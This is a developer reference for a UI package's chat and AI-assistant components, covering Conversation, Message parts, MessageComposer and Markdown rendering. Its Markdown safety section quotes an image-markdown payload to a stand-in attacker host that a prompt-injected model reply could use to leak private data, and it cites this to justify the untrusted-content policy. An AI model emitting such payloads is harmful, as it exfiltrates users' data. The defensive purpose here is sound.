# Chat and AI assistant parts in 2.x

Use this reference in a 2.x project when a screen shows a conversation: person-to-person messages, or an AI assistant chat with streamed replies, reasoning, sources, tool calls, and a composer. Docs pages: `components/chat-and-messaging`, `components/conversation`, `components/markdown`. Confirm the props in the installed package before writing them.

Lymo draws the bubble `Message` set and the three `Message action` composer types. It does not draw the assistant parts (`variant="plain"`, `Message.Reasoning`, `Message.Sources`, `Message.Tool`, Stop, attachment chips, auto-grow, `Conversation`, `Markdown`). The package builds them from the same Message, Badge, File type icon, and Close button styles, so use them instead of hand-building a chat.

## Which part for which need

| Need | Use |
| --- | --- |
| The scrolling transcript of a chat that follows a streamed reply and offers a scroll-to-latest button | `Conversation` with `Conversation.Content` and `Conversation.ScrollButton` (`@nesra/ui/conversation`) |
| A list of messages | `Message.List` (an `ol`) with one `Message` (an `article` in an `li`) per message |
| A person-to-person bubble, received or sent | `Message` (`sent` for your own), `Message.Avatar`, `Message.Content`, `Message.Header` with `Message.Author`, `Message.Time` and `Message.Status`, `Message.Bubble` with `Message.Text` |
| A full-width assistant reply with no bubble | `Message variant="plain"` |
| The model's thinking, collapsible | `Message.Reasoning` |
| Citations behind an answer | `Message.Sources` with `Message.Source` |
| One tool call with its state and details | `Message.Tool` |
| Markdown text in a reply (headings, lists, tables, code) | `Markdown` (`@nesra/ui/markdown`) inside `Message.Bubble` |
| A drafted reply or quick replies | `Message.AiSuggestion` (see [Lymo components](lymo-components.md)) |
| The input row | `MessageComposer` with `variant` `minimal`, `textarea`, or `advanced` |
| A Stop button while a reply streams | `MessageComposer status="streaming"` and `onStop` |
| Attached files above the input | `MessageComposer.Attachments` with `MessageComposer.Attachment` |
| An input that grows with its text | `MessageComposer.Input autoGrow` (and `maxRows`) |
| A panel beside the chat for generated code or a document | `ArtifactPanel`, see [Artifact Panel and Graph View](artifact-panel-and-graph-view.md) |

Do not build a message list from `div` bubbles, a custom thinking disclosure, a "Used N sources" row, a tool-call card, a streaming Stop button, or a scroll-to-bottom effect. Each one exists.

## Layout of a whole chat

`Conversation` fills its parent's height, so the parent needs a height. In a flex column with a composer below, give `Conversation` `className="flex-1"`. The chat area beside an `ArtifactPanel` needs `min-w-0 flex-1`.

```tsx
import { Conversation } from "@nesra/ui/conversation";
import { Message, MessageComposer } from "@nesra/ui/message";

export function Chat() {
  return (
    <div className="flex h-[640px] min-w-0 flex-1 flex-col">
      <Conversation aria-label="Chat with Nesra AI" className="flex-1">
        <Conversation.Content>
          <Message.List aria-label="Messages">
            <Message sent>
              <Message.Content>
                <Message.Bubble>
                  <Message.Text>What drove revenue last week?</Message.Text>
                </Message.Bubble>
              </Message.Content>
            </Message>
          </Message.List>
        </Conversation.Content>
        <Conversation.ScrollButton />
      </Conversation>
      <MessageComposer onSubmit={handleSubmit}>
        <MessageComposer.Input aria-label="Message" />
        <MessageComposer.Actions>
          <MessageComposer.Send />
        </MessageComposer.Actions>
      </MessageComposer>
    </div>
  );
}
```

Import every `Message` part from `@nesra/ui/message`. `Message`, `MessageComposer`, and `Conversation` are also exported from the package root.

## Conversation

- The area opens at the newest message without animating, and follows growing content while the view is within 70px of the bottom. Scrolling up in any way, even a few pixels, stops following and shows `Conversation.ScrollButton`. Returning to the bottom follows again.
- The application owns the messages and the stream. `Conversation` reacts to the content's height, so a growing message needs no callback.
- `Conversation.Content` is a `role="log"` named by the root's `aria-label` (default `Conversation`). It sets `aria-relevant="additions"`, so a new message is announced and words streamed into an existing message are not. To have a finished reply read aloud, announce it in your own status region.
- `Conversation.ScrollButton` sits outside the log. Its `variant` and `size` are fixed. `onClick` runs first, and `event.preventDefault()` skips the scroll.
- A custom scroll control uses `useConversation()` (`isAtBottom`, `scrollToBottom`). Render it inside `Conversation` and outside `Conversation.Content`. Outside `Conversation` the hook throws.
- `viewportRef` on `Conversation.Content` takes a callback or object `Ref<HTMLElement>` and points to the scrolling log. Use it to load earlier messages without losing the reading position: before prepending, record `scrollTop` and `scrollHeight`, then after the new content renders add the height difference to `scrollTop`.
- The centered column is 48rem wide at most. `className` on `Conversation.Content` changes that column, not the scroll area.

## Message variants and parts

- `Message` defaults to `variant="bubble"` with a 360px maximum width. A received bubble is gray, a sent bubble (`sent`) is brand-tinted, and the square corner points toward the sender. Do not restyle the bubbles.
- `variant="plain"` is a full-width assistant turn. `Message.Bubble` has no fill, border, or padding, so text and rendered Markdown flow like a document, and `Message.Actions` becomes a row below the content. `Message.Avatar` is optional.
- Image, video, and typing content sit outside a bubble. `Message.Status` (`unread`, `read`, `failed`, with `label`) goes in `Message.Header` after the time of a sent message.
- `Message.Actions` is a toolbar that shows on hover or focus. `open` keeps it visible. Every `Message.Action` needs `label`, and the application owns what it does. `Message.Reaction` is a toggle (`pressed`, `defaultPressed`, `onPressedChange`); the application owns the reaction data and `count`.
- `Message.Typing` is a `status` region: pass a `label` such as `Phoenix Baker is typing`.
- `Message.Video` and `Message.Audio` require `label`. Provide captions or a transcript for recorded speech.

### Message.Reasoning

- While `streaming` is set, the trigger reads "Thinking…" with a pulse and the section opens. When `streaming` ends, the section collapses once and the trigger reads `Thought for {n}s` from `duration` (seconds). Without `duration` the trigger reads "Reasoning".
- A section the person toggled stays as they left it. Passing `open` and `onOpenChange` turns the automatic open and collapse off.
- `defaultOpen` defaults to the value of `streaming`. A string child keeps its line breaks.

### Message.Sources

- A collapsed `Used {n} sources` row. It counts its `Message.Source` children unless `count` is set. It starts collapsed.
- Each `Message.Source` needs `href` and `title`, and takes `description` and `favicon`. It always opens in a new tab with `rel="noopener noreferrer"`, so do not pass `target` or `rel`.

### Message.Tool

- `name` and `state` are required. `state` is `pending`, `running`, `completed`, `error`, or `interrupted`. Use `interrupted` for a call the person or the app stopped: it shows a pause icon and a neutral Interrupted badge, so it is not mistaken for a failure or a success.
- With `input` or `output` the row is a button that reveals them. Both start collapsed. A string renders in a monospace block. Pass a node, such as a `CodeSnippet`, to render it as given.
- The name and state label sit in a `status` region, so a state change is announced politely. Update `state` in place instead of replacing the part.

## MessageComposer

- `variant` is `minimal` (the default, one line beside an icon send button), `textarea` (128px area with a Link Send button), or `advanced` (resizable card with `MessageComposer.Actions` at the top right and `MessageComposer.Footer` with `MessageComposer.FooterButton` below). Each `MessageComposer.Tool` needs `label`.
- Enter submits the form and Shift+Enter inserts a line. On a coarse pointer (`(pointer: coarse)`) Enter inserts a line instead. `submitOnEnter={false}` turns Enter-to-send off, and `submitOnEnter="always"` sends with Enter on a touch device too. Repeated Enter while a draft is submitting does not send it twice.
- `status="streaming"` turns `MessageComposer.Send` into a Stop generating button in every variant. It has `type="button"`, calls the root's `onStop`, and never submits the form. Without `onStop`, Stop is disabled. The input stays editable and Enter does not submit until `status` returns to `ready`. The application cancels the request. Set `status` from the request state, and give `onStop` the abort.
- `stopLabel` on `MessageComposer.Send` changes the Stop name for a translated screen. It does not change Send.
- Focus is managed for you: pressing Stop moves focus to the message field, focus moves from Send to Stop when streaming starts, and from Stop to the field when the reply ends. Do not add your own focus calls.
- `MessageComposer.Attachments` is a list named `Attachments`, one `MessageComposer.Attachment` per file. It shows a File type icon picked from the `fileName` extension (an unknown extension uses `empty`), or a `thumbnail`. `fileSize` is a formatted string and is hidden while `uploading`. `onRemove` adds the remove button named `Remove {fileName}`. The application owns the files, uploads, and removal.
- `autoGrow` grows the field from the variant's height. `maxRows` caps it, and the field scrolls after that. The field uses CSS `field-sizing: content` where the browser has it and measures the content elsewhere.
- `MessageComposer.Input` is named `Message` unless you set `aria-label` or `aria-labelledby`.

## Markdown

`Markdown` renders a string, such as an AI reply, with Nesra text styles. Fenced code becomes a Horizontal `CodeSnippet` with line numbers and a copy button, a rule becomes a `Divider`, and a table wider than its column scrolls inside a `HorizontalScroll`. Do not add a second Markdown renderer or style the elements with `prose` classes.

```tsx
import { Markdown } from "@nesra/ui/markdown";

<Markdown streaming={isStreaming} contentPolicy="untrusted" headingOffset={1}>
  {reply}
</Markdown>;
```

| Need | Prop |
| --- | --- |
| The reply is still arriving | `streaming`. Markdown closes what the last block leaves open before it parses, so a partial reply renders like the finished one. Set it back to `false` when the reply is complete. A finished code block is not highlighted again as later text arrives. |
| A model reply that can contain private data | `contentPolicy="untrusted"`. It removes every link destination (relative, mail, and autolinks) so links render as text, renders images as "Image blocked" text with their alt text, skips raw HTML, and renders task checkboxes as Complete or Incomplete text. These renderers win over `components`. |
| Reply headings should not compete with the page `h1` | `headingOffset={1}` starts reply headings at `h2`. |
| Jump links to reply headings | `headingIds`, a map from a heading's starting source line to its `id`. |
| Replace one element's renderer | `components`, keyed by tag name. Images, links, inline code, and emphasis sit inside a paragraph, so their renderers must return phrasing content such as `span`: a `div` or `figure` there breaks hydration after server rendering. Give custom renderers stable component identities. |

The Markdown API table in the docs lists `children`, `streaming`, `components`, and `className`. `contentPolicy`, `headingOffset`, and `headingIds` are real props of the installed package (see `MarkdownProps`), documented in the Untrusted replies section.

Safety rules:

- Raw HTML in the source renders as visible text and is never parsed. A `javascript:` or other unsafe URL renders without the URL. External links open in a new tab with `rel="noreferrer noopener"`.
- Images load from any `http:` or `https:` URL as soon as they render. A model reply can include `![](https://attacker.example/?d=secret)` after a prompt injection, and the browser sends that data without a click. When replies can repeat private data, use `contentPolicy="untrusted"`, or restrict hosts with a `components.img` renderer that gives its own `className`.
- Streaming announcements stay with the application. Markdown does not announce words as they arrive.

## Light and Dark, and what not to change

Chat parts follow the page theme: Dark applies when an ancestor has the `dark` class or `data-theme="dark"`. Received bubbles use `bg-secondary`, sent bubbles use `utility-brand-50` with a `utility-brand-200` border, and the action panel is the light `bg-primary_alt` with `overlay-md`. Video overlay buttons keep a fixed 50% black scrim on purpose in both modes. Do not recolor these with classes or hex values.

## Pitfalls

- A `Conversation` inside a parent without a height collapses. Give the parent a height, or `flex-1` inside a flex column.
- `Message.Sources` and `Message.Tool` are collapsible disclosures: do not wrap them in another button or add your own `aria-expanded`.
- Passing `open` to `Message.Reasoning` turns off its automatic open while streaming and collapse once when streaming ends. Leave `open` unset to keep that behavior.
- `controls` is not accepted on `Message.Video` because the overlay provides them. Pass caption `track` elements as children.
- The package does not announce new messages, unread counts, or loading of older history beyond the log's additions. The application owns those announcements.
